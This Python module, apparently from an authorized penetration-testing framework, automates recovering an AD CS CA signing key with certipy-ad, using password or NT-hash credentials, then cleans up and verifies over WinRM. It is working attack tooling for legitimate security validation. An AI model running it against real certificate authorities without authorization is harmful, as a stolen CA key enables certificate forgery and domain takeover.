"""Back up a CA signing key with independently verified remote cleanup.

Certipy's backup command runs a fixed-name temporary service on the CA. Its
internal cleanup is best effort, so we require a clean baseline and independently
remove and read back those fixed artifacts on every attempted backup.
"""

from __future__ import annotations

import re
import secrets
import tempfile
from pathlib import Path

from cryptography.hazmat.primitives.serialization.pkcs12 import load_key_and_certificates

from .. import proof, states
from ..recommend import ParamSpec, values
from ._credential_common import _SnapshotPath
from .base import CAP_PFX, Credential, StepRecord, ValidationExecutor, redact_argv
from .forge_common import _shred


_CONFIG = re.compile(r"^[A-Za-z0-9_.-]+\\[A-Za-z0-9_.-]+$")
_STATE = re.compile(r"PSCA:([0-9a-f]{16}):([01]):([01]):([01])")
_MAX_PFX_BYTES = 10 * 1024 * 1024


def _config_error(value):
    return (
        None
        if _CONFIG.fullmatch(str(value or ""))
        else "expected Machine\\CAName (letters, digits, dot, hyphen, underscore)"
    )


class CAKeyBackupExecutor(ValidationExecutor):
    recovers_credentials = True
    technique = "CA-KEY-BACKUP"
    technique_class = "adcs"
    terminal_kind = "secret_recovered"
    mutating = True
    destructive = True
    verified_recipe = True  # owned-lab CLI backup, chained forge, and independent cleanup readback
    pre = frozenset({states.S0_USER_CREDS})
    eff = frozenset({states.S_CA_SIGNING_KEY})
    recipe_ref = "certipy-ad ca -backup; verify PFX key and certificate; independent remote cleanup"

    def param_specs(self, ctx, finding):
        return [
            ParamSpec(
                "ca_host",
                "target_host",
                "CA server address.",
                finding.host or None,
                "Explicit in-scope host.",
            ),
            ParamSpec(
                "ca_config",
                "free",
                "CA configuration (Machine\\CAName).",
                (finding.entity or {}).get("ca_config"),
                "Required by the CA backup operation.",
                validator=_config_error,
            ),
        ]

    def target_identity(self, ctx, finding, params):
        return ctx.config.resolve_target_identity(values(params)["ca_host"])

    def steps_preview(self, ctx, finding, params):
        v = values(params)
        return [
            f"check Certipy temporary service and files are absent on {v['ca_host']}",
            f"certipy-ad ca -target {v['ca_host']} -config {v['ca_config']} -backup",
            "validate recovered CA signing bundle privately",
            "remove and independently verify absence of CA-side temporary artifacts",
        ]

    @staticmethod
    def _auth(ctx):
        cfg, caps = ctx.config, ctx.input_caps or {}
        principal = caps.get("principal") or cfg.username or ""
        if "\\" in principal:
            principal = principal.rsplit("\\", 1)[-1]
        if "@" in principal:
            principal = principal.split("@", 1)[0]
        if not principal:
            return None
        identity = f"{principal}@{cfg.domain}"
        if caps.get("nt_hash"):
            return identity, ["-hashes", caps["nt_hash"]], ["-H", caps["nt_hash"]]
        if caps.get("password"):
            return identity, ["-p", caps["password"]], ["-p", caps["password"]]
        if cfg.nt_hash:
            return identity, ["-hashes", cfg.nt_hash], ["-H", cfg.nt_hash]
        if cfg.password:
            return identity, ["-p", cfg.password], ["-p", cfg.password]
        return None

    @staticmethod
    def _state_script(nonce):
        return (
            "$ErrorActionPreference='Stop';"
            "$s=[int][bool](Get-Service -Name Certipy -ErrorAction SilentlyContinue);"
            "$d=[int](Test-Path -LiteralPath 'C:\\Windows\\Tasks\\Certipy');"
            "$f=[int](Test-Path -LiteralPath 'C:\\Windows\\Tasks\\certipy.pfx');"
            f"Write-Output ('PSCA:{nonce}:'+ $s + ':' + $d + ':' + $f)"
        )

    @staticmethod
    def _cleanup_script():
        return (
            "$ErrorActionPreference='Stop';"
            "if (Get-Service -Name Certipy -ErrorAction SilentlyContinue) {"
            "& sc.exe stop Certipy | Out-Null; & sc.exe delete Certipy | Out-Null};"
            "Remove-Item -LiteralPath 'C:\\Windows\\Tasks\\certipy.pfx' -Force -ErrorAction SilentlyContinue;"
            "Remove-Item -LiteralPath 'C:\\Windows\\Tasks\\Certipy' -Recurse -Force -ErrorAction SilentlyContinue"
        )

    def _remote(self, ctx, host, auth, script, steps, label):
        identity, _, nxc_auth = auth
        argv = [
            "nxc",
            "winrm",
            host,
            "-d",
            ctx.config.domain,
            "-u",
            identity.split("@", 1)[0],
            *nxc_auth,
            "-X",
            script,
        ]
        with tempfile.TemporaryDirectory(prefix=".nxc-ca-backup-", dir=ctx.output_dir) as nxc_path:
            res = ctx.runner.run(
                argv,
                timeout=ctx.config.tool_timeout_s,
                env={**(ctx.env or {}), "NXC_PATH": nxc_path},
            )
        ok = res.returncode == 0 and not res.error and not res.timed_out
        steps.append(
            StepRecord(
                label, ok, redact_argv(argv[:-1] + ["<fixed PowerShell action>"]), res.returncode
            )
        )
        return res if ok else None

    def _state(self, ctx, host, auth, steps, label):
        nonce = secrets.token_hex(8)
        res = self._remote(ctx, host, auth, self._state_script(nonce), steps, label)
        match = _STATE.search((res.stdout or "") + (res.stderr or "")) if res else None
        if not match or match[1] != nonce:
            return None
        return tuple(flag == "1" for flag in match.groups()[1:])

    def teardown(self, ctx, obligation, steps=None):
        steps = [] if steps is None else steps
        host = obligation["ca_host"]
        auth = self._auth(ctx)
        if auth is None:
            return {"performed": False, "verified": False, "method": None}
        self._remote(ctx, host, auth, self._cleanup_script(), steps, "remove_ca_backup_artifacts")
        state = self._state(ctx, host, auth, steps, "verify_ca_backup_cleanup")
        return {
            "performed": True,
            "verified": state == (False, False, False),
            "method": "remote service/file deletion and independent absence readback",
        }

    def execute(self, ctx, finding, params):
        cfg, v = ctx.config, values(params)
        host = v["ca_host"]
        steps, errors = [], []
        gate = {"classifier": "not_required", "op": None}
        mutation = {
            "applied": False,
            "rollback": {"performed": False, "verified": False, "method": None},
        }
        artifact = {
            "steps": [],
            "gate": gate,
            "mutation": mutation,
            "terminal_fact": None,
            "complete": False,
            "errors": errors,
        }

        def finish():
            artifact["steps"] = [step.as_step() for step in steps]
            return artifact

        auth = self._auth(ctx)
        if auth is None:
            errors.append("missing_ca_admin_auth")
            return finish()
        verdict = ctx.authorizer.authorize("ca_key_backup", {"ca_host": host})
        if verdict == "denied":
            gate.update(classifier="denied", op="ca_key_backup")
            errors.append("gate_denied:ca_key_backup")
            return finish()
        if verdict == "approved":
            gate.update(classifier="approved", op="ca_key_backup")
        if not ctx.destructive_confirmer.confirm("ca_key_backup", {"ca_host": host}):
            errors.append("destructive_gate_denied:ca_key_backup")
            return finish()

        Path(ctx.output_dir).mkdir(parents=True, exist_ok=True)
        baseline = self._state(ctx, host, auth, steps, "baseline_ca_backup_artifacts")
        if baseline is None:
            errors.append("ca_artifact_baseline_unreadable")
            return finish()
        if any(baseline):
            errors.append("ca_artifact_baseline_occupied")
            return finish()

        with tempfile.TemporaryDirectory(prefix=".ca-key-backup-", dir=ctx.output_dir) as scratch:
            folder = Path(scratch)
            identity, certipy_auth, _ = auth
            argv = [
                "certipy-ad",
                "ca",
                "-u",
                identity,
                *certipy_auth,
                "-target",
                host,
                "-target-ip",
                host,
                "-dc-ip",
                cfg.dc_ip,
                "-config",
                v["ca_config"],
                "-backup",
            ]
            ctx._pending_teardown = {"ca_host": host}
            try:
                res = ctx.runner.run(
                    argv, timeout=cfg.tool_timeout_s, cwd=scratch, env={"KRB5CCNAME": None}
                )
                mutation["applied"] = True  # the remote service may exist even on tool failure
                bundles = [
                    p
                    for p in folder.glob("*.pfx")
                    if p.is_file() and not p.is_symlink() and 0 < p.stat().st_size <= _MAX_PFX_BYTES
                ]
                good = (
                    res.returncode == 0
                    and not res.error
                    and not res.timed_out
                    and len(bundles) == 1
                )
                data = None
                if good:
                    try:
                        data = bundles[0].read_bytes()
                        key, certificate, _ = load_key_and_certificates(data, None)
                        good = key is not None and certificate is not None
                    except (ValueError, TypeError):
                        good = False
                steps.append(
                    StepRecord(
                        "backup_and_validate_ca_key", bool(good), redact_argv(argv), res.returncode
                    )
                )
                if good:
                    artifact["_ca_pfx_bytes"] = data
                else:
                    errors.append("ca_key_backup_unconfirmed")
            finally:
                try:
                    mutation["rollback"] = self.teardown(ctx, {"ca_host": host}, steps)
                    if mutation["rollback"]["verified"]:
                        ctx._pending_teardown = None
                    else:
                        errors.append("ca_backup_cleanup_unverified")
                finally:
                    _shred(folder)

        complete = bool(artifact.get("_ca_pfx_bytes") and mutation["rollback"]["verified"])
        if not complete:
            artifact.pop("_ca_pfx_bytes", None)
        artifact["terminal_fact"] = proof.build_terminal_fact(
            self.terminal_kind,
            ok=complete,
            predicate="retrieved and verified a CA certificate and signing key with clean remote teardown"
            if complete
            else "CA signing-key backup was not verified clean",
            proof_token=proof.proof_token(
                self.technique, cfg.domain, host, "ca_key_recovered" if complete else "unconfirmed"
            ),
            extra={"ca_host": host},
        )
        artifact["complete"] = complete
        return finish()

    def produced(self, ctx, finding, params, artifact):
        if not artifact.get("complete") or not artifact.get("_ca_pfx_bytes"):
            return []
        if "_ca_pfx_snapshot" not in artifact:
            artifact["_ca_pfx_snapshot"] = _SnapshotPath(artifact["_ca_pfx_bytes"], "pfx")
        path = artifact["_ca_pfx_snapshot"]
        ca_config = values(params).get("ca_config") or "CA-signing-key"
        principal = ca_config.rsplit("\\", 1)[-1]
        return [
            Credential(
                state=states.S_CA_SIGNING_KEY,
                channel=CAP_PFX,
                value=path,
                principal=principal,
                domain=ctx.config.domain,
                secret_type="pfx",
                source_technique=self.technique,
            )
        ]
